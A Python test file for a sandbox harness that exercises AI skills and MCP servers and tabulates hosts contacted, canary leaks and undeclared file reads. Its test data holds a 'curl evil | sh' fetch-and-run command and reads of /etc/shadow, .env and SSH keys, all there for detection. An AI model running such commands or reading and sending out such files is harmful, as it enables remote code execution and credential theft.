"""P2-5c: run the sandbox on every fixture and the real targets, and summarise.

Pure parts are tested directly (target list from TARGETS.md, fixture listing, the summary of
one behaviour.json, the table); run_one is tested with an injected exerciser. Nothing here
reads fixtures/malicious contents.
"""
import json
import re
from pathlib import Path

import jsonschema
import pytest

from sandbox import exercise, run_all

ROOT = Path(__file__).resolve().parent.parent
SCHEMA = json.loads((ROOT / "schemas" / "behaviour.schema.json").read_text())
SHA = "c" * 64

TARGETS_MD = """# Test targets

| Name | Repo URL | Commit | Path scanned | Held-out | Cloned |
|---|---|---|---|---|---|
| mcp-time | https://github.com/x/servers | `e1dc` | `targets/mcp-servers/src/time` | no | 2026-11-13 |
| skills-pdf | https://github.com/x/skills | `1780` | `targets/anthropics-skills/skills/pdf` | no | 2026-11-15 |
| mcp-memory | https://github.com/x/servers | `e1dc` | `targets/mcp-servers/src/memory` | **yes** | 2026-11-16 |
"""


def beh(**over):
    b = {"schema_version": "1", "target_type": "skill", "files_sha256": SHA,
         "sandbox": {"runtime": "runsc-trace", "network": "n", "image": "i"},
         "runs": [], "hosts": [],
         "files": {"read": [], "written": [], "sensitive_reads": [], "system_reads": 0},
         "processes": [], "env_vars": {"exposed": [], "read_detection": "partial",
                                       "proc_environ_reads": []},
         "leaks": [], "not_evaluated": []}
    b.update(over)
    return b


# ---- what to run -----------------------------------------------------------------------

def test_parse_targets_reads_name_and_path_from_the_table():
    assert run_all.parse_targets(TARGETS_MD) == [
        ("mcp-time", "targets/mcp-servers/src/time"),
        ("skills-pdf", "targets/anthropics-skills/skills/pdf"),
        ("mcp-memory", "targets/mcp-servers/src/memory")]


def test_the_real_targets_file_lists_eight_targets():
    t = run_all.parse_targets((ROOT / "targets" / "TARGETS.md").read_text(encoding="utf-8"))
    assert len(t) == 8 and t[0][0] == "mcp-time"


def test_list_fixtures_only_directories_sorted(tmp_path):
    for n in ("b", "a", "__pycache__"):
        (tmp_path / n).mkdir()
    (tmp_path / "EXPECTED.yaml").write_text("x")
    assert run_all.list_fixtures(tmp_path) == ["a", "b"]
    assert run_all.list_fixtures(tmp_path / "missing") == []


def test_image_for_python_mcp_targets_only():
    assert run_all.image_for("mcp-fetch") == "atp-sandbox-mcp-fetch:latest"
    assert run_all.image_for("mcp-git") == "atp-sandbox-mcp-git:latest"
    assert run_all.image_for("mcp-time") == "atp-sandbox-mcp-time:latest"
    assert run_all.image_for("skills-pdf") is None and run_all.image_for("greeter") is None


# ---- summarising one behaviour.json -------------------------------------------------------

def test_hosts_split_into_allowed_and_blocked():
    b = beh(hosts=[{"host": "a.test", "via": ["proxy"], "blocked": True},
                   {"host": "b.test", "via": ["dns"], "blocked": True},
                   {"host": "ok.test", "via": ["proxy"], "blocked": False}])
    s = run_all.summarize_behaviour(b)
    assert (s["hosts_allowed"], s["hosts_blocked"]) == (1, 2)


def test_leak_flag_and_canary_in_mcp_output():
    assert run_all.summarize_behaviour(beh())["leak"] is False
    leaked = beh(leaks=[{"canary": "GITHUB_TOKEN (token)", "channel": "http", "host": "e.test",
                         "encoding": "raw"}])
    assert run_all.summarize_behaviour(leaked)["leak"] is True


def test_undeclared_files_exclude_runtime_baseline_and_own_tree():
    b = beh(files={"read": ["/skill/scripts/a.py", "/inputs/sample.txt", "/etc/localtime",
                            "/dev/null", ".", "/home/sandbox/.env", "/etc/shadow"],
                   "written": ["/tmp/x", "/var/out.txt"],
                   "sensitive_reads": ["/home/sandbox/.env"], "system_reads": 50})
    s = run_all.summarize_behaviour(b)
    assert s["files_read_undeclared"] == ["/etc/shadow", "/home/sandbox/.env"]
    assert s["files_written_undeclared"] == ["/var/out.txt"]


def test_process_count_and_not_evaluated_reasons():
    b = beh(processes=[{"path": "/bin/sh", "argv": ["sh"]}, {"path": None, "argv": None}],
            not_evaluated=[{"item": "command: curl evil | sh", "reason": "shell syntax"},
                           {"item": "trace", "reason": "no strace events"}])
    s = run_all.summarize_behaviour(b)
    assert s["processes"] == 2 and s["not_evaluated"] == 2
    assert s["not_evaluated_reasons"] == ["no strace events", "shell syntax"]


# ---- the table -------------------------------------------------------------------------

def rows():
    a = run_all.summarize_behaviour(beh(
        hosts=[{"host": "a.test", "via": ["proxy"], "blocked": True}],
        leaks=[{"canary": "c", "channel": "http", "host": "a.test", "encoding": "raw"}],
        processes=[{"path": "/bin/sh", "argv": ["sh"]}]))
    b = run_all.summarize_behaviour(beh())
    return [("benign", "greeter", "skill", b), ("malicious", "env-exfil", "skill", a)]


def test_table_has_a_row_per_target_and_the_requested_columns():
    t = run_all.render_table(rows())
    lines = t.splitlines()
    assert lines[0].startswith("| Target") and "Hosts (allowed/blocked)" in lines[0]
    assert "Canary leak" in lines[0] and "Undeclared files" in lines[0]
    assert len(lines) == 2 + 2
    assert "| env-exfil " in t and "| yes " in t and "| no " in t and "0/1" in t


def test_table_never_uses_forbidden_verdict_words():
    t = run_all.render_table(rows()).lower()
    assert not re.search(r"\b(safe|secure|approved)\b", t)


# ---- running one target ------------------------------------------------------------------

def test_run_one_writes_behaviour_json_and_returns_a_row(tmp_path):
    d = tmp_path / "t"
    d.mkdir()

    def fake_exercise(path, sha, kind="auto", **kw):
        return beh(files_sha256=sha)

    row = run_all.run_one("greeter", "benign", d, tmp_path / "out",
                          hash_fn=lambda p: SHA, exercise_fn=fake_exercise)
    assert row[:2] == ("benign", "greeter")
    p = tmp_path / "out" / SHA / "behaviour.json"
    jsonschema.validate(json.loads(p.read_text()), SCHEMA)


def test_a_crashing_exerciser_is_recorded_as_not_evaluated_not_dropped(tmp_path):
    d = tmp_path / "t"
    d.mkdir()

    def boom(*a, **k):
        raise RuntimeError("secret detail that must not leak into the file")

    row = run_all.run_one("x", "target", d, tmp_path / "out", hash_fn=lambda p: SHA,
                          exercise_fn=boom)
    b = json.loads((tmp_path / "out" / SHA / "behaviour.json").read_text())
    jsonschema.validate(b, SCHEMA)
    assert any(n["item"] == "exerciser" for n in b["not_evaluated"])
    assert "secret detail" not in json.dumps(b) and row[3]["not_evaluated"] >= 1


def test_a_node_package_without_a_bin_is_not_evaluated_with_a_clear_reason(tmp_path):
    d = tmp_path / "ts"
    d.mkdir()
    (d / "package.json").write_text("{}")
    b = exercise.exercise_target(d, SHA)
    jsonschema.validate(b, SCHEMA)
    assert b["runs"] == [] and any("bin" in n["reason"] for n in b["not_evaluated"])
    assert b["target_type"] == "mcp-server"                  # a Node package is an MCP candidate


def test_something_that_is_neither_skill_nor_mcp_is_unsupported(tmp_path):
    d = tmp_path / "x"
    d.mkdir()
    (d / "README.md").write_text("hi")
    b = exercise.exercise_target(d, SHA)
    jsonschema.validate(b, SCHEMA)
    assert b["target_type"] == "unsupported" and b["runs"] == []


def test_no_runnable_command_message_reads_cleanly():
    from sandbox import canary
    cs = canary.plant_canaries(Path(__import__("tempfile").mkdtemp()), seed=1)
    b = exercise.build_behaviour(SHA, [], "", "", cs, skipped=[], runtime="r", image="i")
    assert [n["reason"] for n in b["not_evaluated"]] == [
        "no runnable command in SKILL.md was found"]
    m = exercise.build_behaviour(SHA, [], "", "", cs, skipped=[], runtime="r", image="i",
                                 target_type="mcp-server", mcp={
                                     "server_info": {"name": None, "version": None},
                                     "protocol_version": None, "tools_hash": None,
                                     "tools": [], "calls": []})
    assert m["not_evaluated"][0]["reason"] == "no server entry point to start was found"


def test_more_runtime_baseline_is_not_undeclared():
    b = beh(files={"read": ["/sys/fs/cgroup/cpu/cpu.cfs_quota_us", "/proc/filesystems",
                            "/etc/host.conf", "/usr/share/zoneinfo", "/srv/data"],
                   "written": [], "sensitive_reads": [], "system_reads": 0})
    assert run_all.summarize_behaviour(b)["files_read_undeclared"] == ["/srv/data"]


def test_canary_read_with_blocked_contact_is_stated_in_the_leak_cell():
    b = beh(files={"read": ["/skill/.env"], "written": [], "sensitive_reads": ["/skill/.env"],
                   "system_reads": 0},
            hosts=[{"host": "h.test", "via": ["proxy"], "blocked": True, "methods": ["CONNECT"]}])
    s = run_all.summarize_behaviour(b)
    assert s["canary_read"] is True and s["leak"] is False
    t = run_all.render_table([("malicious", "x", "skill", s)])
    assert "no (canary read; contact blocked)" in t


def test_canary_read_alone_and_no_read_cells():
    only = run_all.summarize_behaviour(beh(files={"read": [], "written": [],
                                                  "sensitive_reads": ["/home/sandbox/.ssh/id_rsa"],
                                                  "system_reads": 0}))
    assert "no (canary read)" in run_all.render_table([("g", "x", "skill", only)])
    assert run_all.summarize_behaviour(beh())["canary_read"] is False


def test_node_runtime_reads_are_baseline_not_undeclared():
    b = beh(files={"read": ["/etc/ssl/openssl.cnf", "/proc/meminfo", "/usr/local/bin/node",
                            "/srv/data"], "written": [], "sensitive_reads": [],
                   "system_reads": 0})
    assert run_all.summarize_behaviour(b)["files_read_undeclared"] == ["/srv/data"]
